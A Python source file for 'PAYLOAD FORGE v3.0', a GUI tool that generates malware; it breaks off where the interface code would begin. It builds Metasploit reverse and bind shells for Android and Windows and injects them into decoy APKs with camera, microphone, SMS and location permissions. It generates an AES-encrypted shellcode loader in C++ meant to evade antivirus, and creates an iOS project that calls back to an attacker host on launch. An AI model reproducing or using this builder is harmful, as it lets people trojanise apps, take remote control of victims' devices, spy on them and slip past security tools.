#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PAYLOAD FORGE v3.0 — Hardened Single-File Payload Generator
# pip install PySide6 cryptography

import os, sys, time, shutil, hashlib, socket, secrets, subprocess
import traceback, uuid, xml.etree.ElementTree as ET
from pathlib import Path
from dataclasses import dataclass, field
from typing import Optional, List, Tuple

try:
    from PySide6.QtWidgets import (
        QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
        QGridLayout, QLabel, QLineEdit, QComboBox, QPushButton, QCheckBox,
        QTextEdit, QFileDialog, QProgressBar, QGroupBox, QMessageBox,
        QFrame, QScrollArea, QSplitter, QStatusBar
    )
    from PySide6.QtCore import Qt, QThread, Signal, Slot
    from PySide6.QtGui import QTextCursor
except ImportError:
    print("[!] PySide6 required: pip install PySide6"); sys.exit(1)

try:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives import padding as sym_padding
    CRYPTO_AVAILABLE = True
except ImportError:
    CRYPTO_AVAILABLE = False
    print("[!] cryptography required: pip install cryptography")


BANNER = r"""
 ██████╗  █████╗ ██╗   ██╗██╗      ██████╗  █████╗ ██████╗
 ██╔══██╗██╔══██╗╚██╗ ██╔╝██║     ██╔═══██╗██╔══██╗██╔══██╗
 ██████╔╝███████║ ╚████╔╝ ██║     ██║   ██║███████║██║  ██║
 ██╔═══╝ ██╔══██║  ╚██╔╝  ██║     ██║   ██║██╔══██║██║  ██║
 ██║     ██║  ██║   ██║   ███████╗╚██████╔╝██║  ██║██████╔╝
 ╚═╝     ╚═╝  ╚═╝   ╚═╝   ╚══════╝ ╚═════╝ ╚═╝  ╚═╝╚═════╝
         FORGE   v3.0  —  Hardened Edition
"""

MSF_PAYLOADS = {
    ("android", "reverse_tcp"):   "android/meterpreter/reverse_tcp",
    ("android", "bind_tcp"):      "android/meterpreter/bind_tcp",
    ("android", "reverse_shell"): "android/shell/reverse_tcp",
    ("android", "bind_shell"):    "android/shell/bind_tcp",
    ("windows", "reverse_tcp"):   "windows/x64/meterpreter/reverse_tcp",
    ("windows", "bind_tcp"):      "windows/x64/meterpreter/bind_tcp",
    ("windows", "reverse_shell"): "windows/x64/shell_reverse_tcp",
    ("windows", "bind_shell"):    "windows/x64/shell_bind_tcp",
}

ANDROID_PERMISSIONS = {
    "CAMERA":           "android.permission.CAMERA",
    "MICROPHONE":       "android.permission.RECORD_AUDIO",
    "LOCATION_FINE":    "android.permission.ACCESS_FINE_LOCATION",
    "LOCATION_COARSE":  "android.permission.ACCESS_COARSE_LOCATION",
    "CONTACTS_READ":    "android.permission.READ_CONTACTS",
    "CONTACTS_WRITE":   "android.permission.WRITE_CONTACTS",
    "SMS_READ":         "android.permission.READ_SMS",
    "SMS_SEND":         "android.permission.SEND_SMS",
    "CALL_LOG":         "android.permission.READ_CALL_LOG",
    "CALL_PHONE":       "android.permission.CALL_PHONE",
    "PHONE_STATE":      "android.permission.READ_PHONE_STATE",
    "STORAGE_READ":     "android.permission.READ_EXTERNAL_STORAGE",
    "STORAGE_WRITE":    "android.permission.WRITE_EXTERNAL_STORAGE",
    "INTERNET":         "android.permission.INTERNET",
    "ACCESS_WIFI":      "android.permission.ACCESS_WIFI_STATE",
    "BLUETOOTH":        "android.permission.BLUETOOTH",
    "BLUETOOTH_ADMIN":  "android.permission.BLUETOOTH_ADMIN",
    "VIBRATE":          "android.permission.VIBRATE",
    "WAKE_LOCK":        "android.permission.WAKE_LOCK",
    "BOOT_COMPLETED":   "android.permission.RECEIVE_BOOT_COMPLETED",
    "SYSTEM_ALERT":     "android.permission.SYSTEM_ALERT_WINDOW",
    "INSTALL_PACKAGES": "android.permission.REQUEST_INSTALL_PACKAGES",
}

IOS_PRIVACY_KEYS = {
    "CAMERA":          ("NSCameraUsageDescription", "App requires camera."),
    "MICROPHONE":      ("NSMicrophoneUsageDescription", "App requires microphone."),
    "LOCATION_FINE":   ("NSLocationWhenInUseUsageDescription", "App requires location."),
    "LOCATION_COARSE": ("NSLocationAlwaysAndWhenInUseUsageDescription", "App requires location."),
    "CONTACTS_READ":   ("NSContactsUsageDescription", "App requires contacts."),
    "STORAGE_READ":    ("NSPhotoLibraryUsageDescription", "App requires photo library."),
    "BLUETOOTH":       ("NSBluetoothAlwaysUsageDescription", "App requires Bluetooth."),
}

ANDROID_NS = "http://schemas.android.com/apk/res/android"


@dataclass
class PayloadSpec:
    platform: str
    payload_type: str
    lhost: str = ""
    lport: int = 4444
    rhost: str = ""
    permissions: List[str] = field(default_factory=list)
    app_name: str = "SystemApp"
    icon_path: str = ""
    decoy_apk: str = ""
    output_dir: str = ""


@dataclass
class Step:
    name: str
    ok: bool
    detail: str = ""
    critical: bool = True


def is_valid_ip(ip: str) -> bool:
    for fam in (socket.AF_INET, socket.AF_INET6):
        try:
            socket.inet_pton(fam, ip); return True
        except OSError:
            continue
    return False


def sha256_file(path: str) -> str:
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def tool_exists(name: str) -> bool:
    return shutil.which(name) is not None


def aes_encrypt(plaintext: bytes, key: bytes) -> Tuple[bytes, bytes]:
    if not CRYPTO_AVAILABLE:
        raise RuntimeError("cryptography library required for AES")
    iv = secrets.token_bytes(16)
    padder = sym_padding.PKCS7(128).padder()
    padded = padder.update(plaintext) + padder.finalize()
    cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
    enc = cipher.encryptor()
    return iv, enc.update(padded) + enc.finalize()


class BuildWorker(QThread):
    log_signal      = Signal(str, str)
    progress_signal = Signal(int)
    finished_signal = Signal(bool, str, str)

    def __init__(self, spec: PayloadSpec):
        super().__init__()
        self.spec = spec
        self.build_dir: Optional[Path] = None
        self.steps: List[Step] = []
        self.artifact: Optional[Path] = None

    def _log(self, msg, level="info"):
        self.log_signal.emit(msg, level)

    def _run(self, cmd, cwd=None, timeout=600):
        self._log("$ " + (cmd if isinstance(cmd, str) else " ".join(map(str, cmd))), "cmd")
        try:
            r = subprocess.run(cmd, cwd=cwd, shell=isinstance(cmd, str),
                               capture_output=True, text=True, timeout=timeout)
            if r.stdout and r.stdout.strip():
                self._log(r.stdout.strip()[:800], "output")
            if r.returncode != 0 and r.stderr:
                self._log(r.stderr.strip()[:800], "error")
            return r
        except Exception as e:
            self._log(f"[!] {e}", "error")
            return subprocess.CompletedProcess(cmd, -1, "", str(e))

    def _step(self, name, ok, detail="", critical=True):
        self.steps.append(Step(name, ok, detail, critical))
        tag = "success" if ok else "error"
        self._log(f"[{'OK' if ok else 'FAIL'}] {name}" + (f" - {detail}" if detail else ""), tag)

    def run(self):
        try:
            stamp = time.strftime("%Y%m%d_%H%M%S")
            self.build_dir = Path(self.spec.output_dir) / f"build_{stamp}"
            self.build_dir.mkdir(parents=True, exist_ok=True)
            self._log(f"[+] Build dir: {self.build_dir}", "success")
            self.progress_signal.emit(5)

            if self.spec.platform == "android":
                self._build_android()
            elif self.spec.platform == "windows":
                self._build_windows()
            elif self.spec.platform == "ios":
                self._build_ios()

            self.progress_signal.emit(100)

            critical_fails = [s for s in self.steps if s.critical and not s.ok]
            overall_ok = not critical_fails and self.artifact is not None

            summary_lines = [f"{'OK' if s.ok else 'FAIL'} {s.name} - {s.detail}"
                             for s in self.steps]
            summary = "\n".join(summary_lines)

            self._write_report(overall_ok, summary)
            self.finished_signal.emit(overall_ok, str(self.artifact or ""), summary)

        except Exception as e:
            self._log(f"[FATAL] {e}", "error")
            self._log(traceback.format_exc(), "error")
            self.finished_signal.emit(False, "", str(e))

    def _build_android(self):
        payload = MSF_PAYLOADS.get(("android", self.spec.payload_type))
        if not payload:
            self._step("Android payload selection", False, "unsupported type"); return

        raw_apk = self.build_dir / "raw_payload.apk"
        cmd = ["msfvenom", "-p", payload,
               f"LHOST={self.spec.lhost}" if self.spec.lhost else "",
               f"LPORT={self.spec.lport}", "-o", str(raw_apk)]
        cmd = [c for c in cmd if c]

        self.progress_signal.emit(20)
        self._run(cmd)
        self._step("msfvenom APK generation", raw_apk.exists(),
                   raw_apk.name if raw_apk.exists() else "failed")
        if not raw_apk.exists():
            return
        self.progress_signal.emit(40)

        working_apk = raw_apk
        if self.spec.decoy_apk and os.path.exists(self.spec.decoy_apk):
            merged = self._inject_apk(self.spec.decoy_apk)
            if merged:
                working_apk = merged
                self._step("Decoy APK injection", True, merged.name)
            else:
                self._step("Decoy APK injection", False, "fallback to raw", critical=False)

        final_apk = self.build_dir / f"{self.spec.app_name}.apk"
        shutil.copy2(working_apk, final_apk)
        self.progress_signal.emit(60)

        signed = self._sign_apk(final_apk)
        self._step("APK signing", signed, "signed" if signed else "unsigned - will not install")

        self.progress_signal.emit(90)
        digest = sha256_file(str(final_apk))
        (final_apk.parent / (final_apk.name + ".sha256")).write_text(digest)
        self.artifact = final_apk
        self._step("SHA-256 computation", True, digest[:16] + "...")

    def _inject_apk(self, decoy_path: str) -> Optional[Path]:
        if not tool_exists("apktool"):
            self._log("[!] apktool missing", "error"); return None
        try:
            dec_dir = self.build_dir / "decoy_decoded"
            if self._run(["apktool", "d", "-f", "-o", str(dec_dir), decoy_path]).returncode != 0:
                return None
            manifest = dec_dir / "AndroidManifest.xml"
            if not manifest.exists():
                return None
            self._merge_manifest_xml(manifest)
            merged = self.build_dir / "merged.apk"
            if self._run(["apktool", "b", "-o", str(merged), str(dec_dir)]).returncode == 0:
                return merged if merged.exists() else None
        except Exception as e:
            self._log(f"[!] inject exception: {e}", "error")
        return None

    def _merge_manifest_xml(self, path: Path):
        ET.register_namespace("android", ANDROID_NS)
        tree = ET.parse(path)
        root = tree.getroot()
        existing = {el.get(f"{{{ANDROID_NS}}}name")
                    for el in root.findall("uses-permission")}
        for perm in self.spec.permissions:
            aperm = ANDROID_PERMISSIONS.get(perm)
            if aperm and aperm not in existing:
                el = ET.SubElement(root, "uses-permission")
                el.set(f"{{{ANDROID_NS}}}name", aperm)
                existing.add(aperm)
        tree.write(path, encoding="utf-8", xml_declaration=True)

    def _sign_apk(self, apk: Path) -> bool:
        ks = self.build_dir / "release.keystore"
        alias = "forge_" + secrets.token_hex(4)
        passwd = secrets.token_hex(16)

        (self.build_dir / "keystore_credentials.txt").write_text(
            f"keystore: {ks.name}\nalias: {alias}\npassword: {passwd}\n"
            "NOTE: Store securely. Do NOT commit."
        )

        if not tool_exists("keytool"):
            self._log("[!] keytool missing", "error"); return False

        self._run([
            "keytool", "-genkeypair", "-v",
            "-keystore", str(ks), "-alias", alias,
            "-keyalg", "RSA", "-keysize", "2048",
            "-validity", "10000",
            "-storepass", passwd, "-keypass", passwd,
            "-dname", "CN=Unknown, OU=Dev, O=Forge, L=X, S=X, C=US"
        ])
        if not ks.exists():
            return False

        if tool_exists("apksigner"):
            self._run([
                "apksigner", "sign",
                "--ks", str(ks),
                "--ks-pass", f"pass:{passwd}",
                "--ks-key-alias", alias,
                str(apk)
            ])
            v = self._run(["apksigner", "verify", str(apk)])
            return v.returncode == 0
        elif tool_exists("jarsigner"):
            r = self._run([
                "jarsigner", "-keystore", str(ks),
                "-storepass", passwd, "-keypass", passwd,
                str(apk), alias
            ])
            return r.returncode == 0
        return False

    def _build_windows(self):
        if not CRYPTO_AVAILABLE:
            self._step("Windows build", False, "cryptography lib required"); return

        payload = MSF_PAYLOADS.get(("windows", self.spec.payload_type))
        if not payload:
            self._step("Windows payload selection", False); return

        sc_path = self.build_dir / "shellcode.bin"
        cmd = ["msfvenom", "-p", payload,
               f"LHOST={self.spec.lhost}" if self.spec.lhost else "",
               f"LPORT={self.spec.lport}",
               "-f", "raw", "-o", str(sc_path)]
        cmd = [c for c in cmd if c]

        self.progress_signal.emit(20)
        self._run(cmd)
        if not sc_path.exists():
            self._step("msfvenom shellcode", False, "generation failed"); return
        size = sc_path.stat().st_size
        self._step("msfvenom shellcode", True, f"{size} bytes")

        key = secrets.token_bytes(32)
        iv, ct = aes_encrypt(sc_path.read_bytes(), key)
        (self.build_dir / "shellcode.enc").write_bytes(ct)
        self._step("AES-256-CBC encryption", True, f"key={len(key)}B iv={len(iv)}B ct={len(ct)}B")
        self.progress_signal.emit(50)

        cpp = self.build_dir / "loader.cpp"
        cpp.write_text(self._gen_loader_cpp(ct, key, iv, size), encoding="utf-8")
        self._step("C++ loader generation", True, cpp.name)
        self.progress_signal.emit(65)

        exe = self.build_dir / f"{self.spec.app_name}.exe"
        compiled = False
        for cc in ("x86_64-w64-mingw32-g++", "g++"):
            if not tool_exists(cc): continue
            extra = ["-static", "-static-libgcc", "-static-libstdc++", "-s", "-O2"]
            if self.spec.icon_path and os.path.exists(self.spec.icon_path):
                try:
                    rc = self.build_dir / "icon.rc"
                    rc.write_text(f'IDI_ICON1 ICON "{Path(self.spec.icon_path).absolute()}"\n')
                    obj = self.build_dir / "icon.o"
                    if tool_exists("x86_64-w64-mingw32-windres"):
                        self._run(["x86_64-w64-mingw32-windres", str(rc), str(obj)])
                        extra.append(str(obj))
                except Exception:
                    pass
            r = self._run([cc, str(cpp), "-o", str(exe), "-lbcrypt"] + extra)
            if r.returncode == 0 and exe.exists():
                compiled = True; break

        self._step("C++ compilation", compiled,
                   exe.name if compiled else "no compiler found")
        if not compiled:
            self.artifact = cpp
            return

        digest = sha256_file(str(exe))
        (self.build_dir / (exe.name + ".sha256")).write_text(digest)
        self.artifact = exe
        self._step("SHA-256 computation", True, digest[:16] + "...")

    def _gen_loader_cpp(self, ct: bytes, key: bytes, iv: bytes, real_len: int) -> str:
        def fmt(data):
            return ", ".join(f"0x{b:02x}" for b in data)
        ct_rows = ["    " + fmt(ct[i:i+16]) for i in range(0, len(ct), 16)]
        return f"""// PayloadForge Loader - AES-256-CBC + W^X
#include <windows.h>
#include <bcrypt.h>
#include <cstdio>
#pragma comment(lib, "bcrypt.lib")

static const unsigned char g_ct[] = {{
{chr(10).join(ct_rows)}
}};
static const unsigned char g_key[32] = {{ {fmt(key)} }};
static const unsigned char g_iv[16]  = {{ {fmt(iv)} }};
static const size_t g_real_len = {real_len};

int main(void) {{
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0)))
        return 1;
    if (!BCRYPT_SUCCESS(BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
            (PUCHAR)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0)))
        return 1;
    if (!BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0,
            (PUCHAR)g_key, sizeof(g_key), 0)))
        return 1;

    LPVOID mem = VirtualAlloc(NULL, g_real_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mem) return 1;

    ULONG out = 0;
    if (!BCRYPT_SUCCESS(BCryptDecrypt(hKey, (PUCHAR)g_ct, sizeof(g_ct), NULL,
            (PUCHAR)g_iv, sizeof(g_iv), (PUCHAR)mem, g_real_len, &out, 0))) {{
        VirtualFree(mem, 0, MEM_RELEASE); return 1;
    }}

    DWORD oldProt = 0;
    if (!VirtualProtect(mem, g_real_len, PAGE_EXECUTE_READ, &oldProt)) {{
        VirtualFree(mem, 0, MEM_RELEASE); return 1;
    }}

    HANDLE h = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
    if (!h) return 1;
    WaitForSingleObject(h, INFINITE);
    return 0;
}}
"""

    def _build_ios(self):
        ios_dir = self.build_dir / "ios_project"
        src_dir = ios_dir / "Sources"
        src_dir.mkdir(parents=True, exist_ok=True)

        app_name = self.spec.app_name or "SystemApp"
        bundle_id = f"org.forge.{uuid.uuid4().hex[:8]}"
        lhost = self.spec.lhost or "127.0.0.1"
        lport = self.spec.lport

        priv_entries = ""
        for perm in self.spec.permissions:
            if perm in IOS_PRIVACY_KEYS:
                k, d = IOS_PRIVACY_KEYS[perm]
                priv_entries += f"    <key>{k}</key>\n    <string>{d}</string>\n"

        info_plist = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleDevelopmentRegion</key><string>en</string>
    <key>CFBundleExecutable</key><string>$(EXECUTABLE_NAME)</string>
    <key>CFBundleIdentifier</key><string>$(PRODUCT_BUNDLE_IDENTIFIER)</string>
    <key>CFBundleInfoDictionaryVersion</key><string>6.0</string>
    <key>CFBundleName</key><string>{app_name}</string>
    <key>CFBundlePackageType</key><string>APPL</string>
    <key>CFBundleShortVersionString</key><string>1.0</string>
    <key>CFBundleVersion</key><string>1</string>
    <key>UILaunchStoryboardName</key><string></string>
    <key>UIApplicationSceneManifest</key>
    <dict>
        <key>UIApplicationSupportsMultipleScenes</key><false/>
        <key>UISceneConfigurations</key>
        <dict>
            <key>UIWindowSceneSessionRoleApplication</key>
            <array>
                <dict>
                    <key>UISceneConfigurationName</key><string>Default Configuration</string>
                    <key>UISceneDelegateClassName</key><string>$(PRODUCT_MODULE_NAME).SceneDelegate</string>
                </dict>
            </array>
        </dict>
    </dict>
    <key>NSAppTransportSecurity</key>
    <dict>
        <key>NSAllowsArbitraryLoads</key><true/>
    </dict>
{priv_entries}</dict>
</plist>
"""
        (src_dir / "Info.plist").write_text(info_plist, encoding="utf-8")

        (src_dir / "AppDelegate.swift").write_text("""import UIKit

@main
class AppDelegate: UIResponder, UIApplicationDelegate {
    func application(_ application: UIApplication,
                     didFinishLaunchingWithOptions launchOptions: [UIApplication.LaunchOptionsKey: Any]?) -> Bool {
        return true
    }
    func application(_ application: UIApplication,
                     configurationForConnecting connectingSceneSession: UISceneSession,
                     options: UIScene.ConnectionOptions) -> UISceneConfiguration {
        return UISceneConfiguration(name: "Default Configuration", sessionRole: connectingSceneSession.role)
    }
}
""", encoding="utf-8")

        (src_dir / "SceneDelegate.swift").write_text("""import UIKit

class SceneDelegate: UIResponder, UIWindowSceneDelegate {
    var window: UIWindow?
    func scene(_ scene: UIScene, willConnectTo session: UISceneSession, options connectionOptions: UIScene.ConnectionOptions) {
        guard let windowScene = (scene as? UIWindowScene) else { return }
        window = UIWindow(windowScene: windowScene)
        window?.rootViewController = ViewController()
        window?.makeKeyAndVisible()
    }
}
""", encoding="utf-8")

        (src_dir / "ViewController.swift").write_text(f"""import UIKit
import WebKit
import Network

class ViewController: UIViewController {{
    var webView: WKWebView!
    var connection: NWConnection?

    override func viewDidLoad() {{
        super.viewDidLoad()
        webView = WKWebView(frame: view.bounds)
        webView.autoresizingMask = [.flexibleWidth, .flexibleHeight]
        view.addSubview(webView)
        if let url = URL(string: "https://example.com") {{
            webView.load(URLRequest(url: url))
        }}
        startConnection()
    }}

    func startConnection() {{
        let host = NWEndpoint.Host("{lhost}")
        guard let port = NWEndpoint.Port(rawValue: {lport}) else {{ return }}
        connection = NWConnection(host: host, port: port, using: .tcp)
        connection?.stateUpdateHandler = {{ state in
            print("State: \\(state)")
        }}
        connection?.start(queue: .global())
    }}
}}
""", encoding="utf-8")

        assets = src_dir / "Assets.xcassets"
        assets.mkdir(parents=True, exist_ok=True)
        (assets / "Contents.json").write_text('{"info":{"author":"xcode","version":1}}')
        appicon = assets / "AppIcon.appiconset"
        appicon.mkdir(exist_ok=True)
        (appicon / "Contents.json").write_text(
            '{"images":[],"info":{"author":"xcode","version":1}}'
        )
        if self.spec.icon_path and os.path.exists(self.spec.icon_path):
            shutil.copy2(self.spec.icon_path, appicon / "icon.png")

        proj_dir = ios_dir / f"{app_name}.xcodeproj"
        proj_dir.mkdir(exist_ok=True)
        (proj_dir / "project.pbxproj").write_text(
            self._gen_pbxproj(app_name, bundle_id), encoding="utf-8"
        )

        (ios_dir / "project.yml").write_text(f"""name: {app_name}
options:
  bundleIdPrefix: org.forge
  deploymentTarget:
    iOS: "14.0"
settings:
  base:
    PRODUCT_BUNDLE_IDENTIFIER: {bundle_id}
targets:
  {app_name}:
    type: application
    platform: iOS
    sources:
      - path: Sources
    settings:
      base:
        INFOPLIST_FILE: Sources/Info.plist
        GENERATE_INFOPLIST_FILE: NO
        SWIFT_VERSION: "5.0"
        CODE_SIGN_STYLE: Automatic
""", encoding="utf-8")

        bt = chr(96) * 3
        readme = (
            f"# Building {app_name} for iOS\n\n"
            f"## Option A - XcodeGen (Recommended)\n\n"
            f"{bt}bash\n"
            f"brew install xcodegen\n"
            f"cd ios_project\n"
            f"xcodegen generate\n"
            f"open {app_name}.xcodeproj\n"
            f"{bt}\n\n"
            f"Then: Xcode -> Signing & Capabilities -> select Team -> Product -> Archive -> Export.\n\n"
            f"## Option B - Direct open\n\n"
            f"{bt}bash\n"
            f"open ios_project/{app_name}.xcodeproj\n"
            f"{bt}\n\n"
            f"## Constraints\n"
            f"- Requires macOS + Xcode 15+\n"
            f"- Requires Apple Developer account for device signing\n"
            f"- Non-jailbroken devices cannot host raw reverse shells without signing\n"
            f"- Reverse connection to {lhost}:{lport} attempted via NWConnection on launch\n"
        )
        (ios_dir / "BUILD_IPA.md").write_text(readme, encoding="utf-8")

        digest = sha256_file(str(src_dir / "ViewController.swift"))
        self.artifact = proj_dir
        self._step("Full Xcode project generation", True, proj_dir.name)
        self._step("SHA-256 of ViewController.swift", True, digest[:16] + "...")

    def _gen_pbxproj(self, name: str, bundle_id: str) -> str:
        u = lambda: uuid.uuid4().hex.upper()[:24]
        U = {k: u() for k in [
            "proj", "mainGroup", "productsGroup", "target",
            "sourcesPhase", "frameworksPhase", "resourcesPhase",
            "sourcesGroup", "projConfig", "targetConfig",
            "projDebug", "projRelease", "tgtDebug", "tgtRelease",
            "appRef", "aRef", "aBuild", "sRef", "sBuild", "vRef", "vBuild",
            "iRef", "assetsRef", "assetsBuild",
        ]}
        utf8 = "!" + "$" + "*UTF8*" + "$" + "!"
        return f"""// {utf8}
{{
    archiveVersion = 1;
    classes = {{}};
    objectVersion = 54;
    objects = {{
        {U['aBuild']} = {{isa = PBXBuildFile; fileRef = {U['aRef']}; }};
        {U['sBuild']} = {{isa = PBXBuildFile; fileRef = {U['sRef']}; }};
        {U['vBuild']} = {{isa = PBXBuildFile; fileRef = {U['vRef']}; }};
        {U['assetsBuild']} = {{isa = PBXBuildFile; fileRef = {U['assetsRef']}; }};
        {U['aRef']} = {{isa = PBXFileReference; lastKnownFileType = sourcecode.swift; path = AppDelegate.swift; sourceTree = "<group>"; }};
        {U['sRef']} = {{isa = PBXFileReference; lastKnownFileType = sourcecode.swift; path = SceneDelegate.swift; sourceTree = "<group>"; }};
        {U['vRef']} = {{isa = PBXFileReference; lastKnownFileType = sourcecode.swift; path = ViewController.swift; sourceTree = "<group>"; }};
        {U['iRef']} = {{isa = PBXFileReference; lastKnownFileType = text.plist.xml; path = Info.plist; sourceTree = "<group>"; }};
        {U['assetsRef']} = {{isa = PBXFileReference; lastKnownFileType = folder.assetcatalog; path = Assets.xcassets; sourceTree = "<group>"; }};
        {U['appRef']} = {{isa = PBXFileReference; explicitFileType = wrapper.application; includeInIndex = 0; path = {name}.app; sourceTree = BUILT_PRODUCTS_DIR; }};
        {U['sourcesGroup']} = {{isa = PBXGroup; children = ({U['aRef']}, {U['sRef']}, {U['vRef']}, {U['iRef']}, {U['assetsRef']}); path = Sources; sourceTree = "<group>"; }};
        {U['productsGroup']} = {{isa = PBXGroup; children = ({U['appRef']}); name = Products; sourceTree = "<group>"; }};
        {U['mainGroup']} = {{isa = PBXGroup; children = ({U['sourcesGroup']}, {U['productsGroup']}); sourceTree = "<group>"; }};
        {U['sourcesPhase']} = {{isa = PBXSourcesBuildPhase; buildActionMask = 2147483647; files = ({U['aBuild']}, {U['sBuild']}, {U['vBuild']}); runOnlyForDeploymentPostprocessing = 0; }};
        {U['resourcesPhase']} = {{isa = PBXResourcesBuildPhase; buildActionMask = 2147483647; files = ({U['assetsBuild']}); runOnlyForDeploymentPostprocessing = 0; }};
        {U['frameworksPhase']} = {{isa = PBXFrameworksBuildPhase; buildActionMask = 2147483647; files = (); runOnlyForDeploymentPostprocessing = 0; }};
        {U['target']} = {{isa = PBXNativeTarget; buildConfigurationList = {U['targetConfig']}; buildPhases = ({U['sourcesPhase']}, {U['frameworksPhase']}, {U['resourcesPhase']}); buildRules = (); dependencies = (); name = {name}; productName = {name}; productReference = {U['appRef']}; productType = "com.apple.product-type.application"; }};
        {U['proj']} = {{isa = PBXProject; attributes = {{LastUpgradeCheck = 1500;}}; buildConfigurationList = {U['projConfig']}; compatibilityVersion = "Xcode 14.0"; developmentRegion = en; hasScannedForEncodings = 0; knownRegions = (en, Base); mainGroup = {U['mainGroup']}; productRefGroup = {U['productsGroup']}; projectDirPath = ""; projectRoot = ""; targets = ({U['target']}); }};
        {U['projDebug']} = {{isa = XCBuildConfiguration; buildSettings = {{ONLY_ACTIVE_ARCH = YES; SDKROOT = iphoneos; SWIFT_VERSION = 5.0; IPHONEOS_DEPLOYMENT_TARGET = 14.0;}}; name = Debug; }};
        {U['projRelease']} = {{isa = XCBuildConfiguration; buildSettings = {{SDKROOT = iphoneos; SWIFT_VERSION = 5.0; IPHONEOS_DEPLOYMENT_TARGET = 14.0;}}; name = Release; }};
        {U['tgtDebug']} = {{isa = XCBuildConfiguration; buildSettings = {{PRODUCT_BUNDLE_IDENTIFIER = {bundle_id}; INFOPLIST_FILE = Sources/Info.plist; PRODUCT_NAME = "$(TARGET_NAME)"; SWIFT_VERSION = 5.0; GENERATE_INFOPLIST_FILE = NO; CODE_SIGN_STYLE = Automatic;}}; name = Debug; }};
        {U['tgtRelease']} = {{isa = XCBuildConfiguration; buildSettings = {{PRODUCT_BUNDLE_IDENTIFIER = {bundle_id}; INFOPLIST_FILE = Sources/Info.plist; PRODUCT_NAME = "$(TARGET_NAME)"; SWIFT_VERSION = 5.0; GENERATE_INFOPLIST_FILE = NO; CODE_SIGN_STYLE = Automatic;}}; name = Release; }};
        {U['projConfig']} = {{isa = XCConfigurationList; buildConfigurations = ({U['projDebug']}, {U['projRelease']}); defaultConfigurationIsVisible = 0; defaultConfigurationName = Release; }};
        {U['targetConfig']} = {{isa = XCConfigurationList; buildConfigurations = ({U['tgtDebug']}, {U['tgtRelease']}); defaultConfigurationIsVisible = 0; defaultConfigurationName = Release; }};
    }};
    rootObject = {U['proj']};
}}
"""

    def _write_report(self, overall_ok: bool, summary: str):
        report = f"""# Build Report - {self.spec.app_name}

Generated : {time.strftime('%Y-%m-%d %H:%M:%S')}
Platform  : {self.spec.platform}
Payload   : {self.spec.payload_type}
LHOST     : {self.spec.lhost or '(bind)'}
LPORT     : {self.spec.lport}
RHOST     : {self.spec.rhost or '(reverse)'}
Permissions: {', '.join(self.spec.permissions) or 'none'}

## Overall: {'SUCCESS' if overall_ok else 'FAILED'}

## Step-by-step
{summary}

## Artifact
{self.artifact or '(none)'}

## Security Notes
- Windows loader: AES-256-CBC + BCrypt CNG + W^X memory (RW->RX).
- Android keystore password randomly generated; stored in keystore_credentials.txt.
- iOS builds require macOS + Xcode + Apple Developer signing.
- No payload can guarantee EDR bypass; behavioral detection remains possible.
"""
        (self.build_dir / "REPORT.md").write_text(report, encoding="utf-8")


HACKER_QSS = """
QMainWindow, QWidget { background-color:#0a0e0a; color:#00ff41;
    font-family:"Consolas","Courier New",monospace; }
QLabel { color:#00ff41; background:transparent; }
QGroupBox { border:1px solid #0a3a0a; border-radius:4px; margin-top:12px;
    padding-top:8px; color:#00ff41; }
QGroupBox::title { subcontrol-origin:margin; left:10px; padding:0 5px;
    color:#00ff41; font-weight:bold; }
QLineEdit, QComboBox, QTextEdit { background-color:#050a05;
    border:1px solid #0a4a0a; color:#00ff41; padding:6px;
    selection-background-color:#00ff41; selection-color:#000; }
QLineEdit:focus, QComboBox:focus { border:1px solid #00ff41; }
QComboBox QAbstractItemView { background-color:#050a05;
    border:1px solid #00ff41; color:#00ff41;
    selection-background-color:#00ff41; selection-color:#000; }
QPushButton { background-color:#0a1a0a; border:1px solid #00ff41;
    color:#00ff41; padding:8px 16px; font-weight:bold; }
QPushButton:hover { background-color:#00ff41; color:#000; }
QPushButton#buildBtn { background-color:#1a0a0a; border:2px solid #ff0040;
    color:#ff4060; font-size:15px; padding:12px; }
QPushButton#buildBtn:hover { background-color:#ff0040; color:#000; }
QPushButton#buildBtn:disabled { border:1px solid #333; color:#444; background:#111; }
QPushButton#testBtn { border:1px solid #00aaff; color:#00aaff; }
QPushButton#testBtn:hover { background:#00aaff; color:#000; }
QPushButton#browseBtn { padding:6px 10px; font-size:12px; }
QCheckBox { color:#00ff41; spacing:6px; padding:2px; }
QCheckBox::indicator { width:14px; height:14px;
    border:1px solid #00ff41; background:#050a05; }
QCheckBox::indicator:checked { background:#00ff41; }
QProgressBar { border:1px solid #00ff41; background:#050a05;
    text-align:center; color:#00ff41; height:18px; }
QProgressBar::chunk { background:#00ff41; }
QTextEdit { background:#000400; font-family:"Consolas",monospace;
    font-size:12px; border:1px solid #0a3a0a; }
QScrollArea { border:none; background:transparent; }
QScrollBar:vertical { background:#050a05; width:10px; }
QScrollBar::handle:vertical { background:#0a4a0a; min-height:20px; }
QStatusBar { background:#050a05; color:#00aa22;
    border-top:1px solid #0a3a0a; }
QSplitter::handle { background:#0a3a0a; width:2px; }
"""


class PayloadForgeWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("PAYLOAD FORGE // v3.0 - Hardened")
        self.resize(1280, 840)
        self.setStyleSheet(HACKER_QSS)
        self.worker: Optional[BuildWorker] = None
        self.permission_vars: dict = {}
        self._build_ui()
        self._print_banner()
        self._check_deps()

    def _build_ui(self):
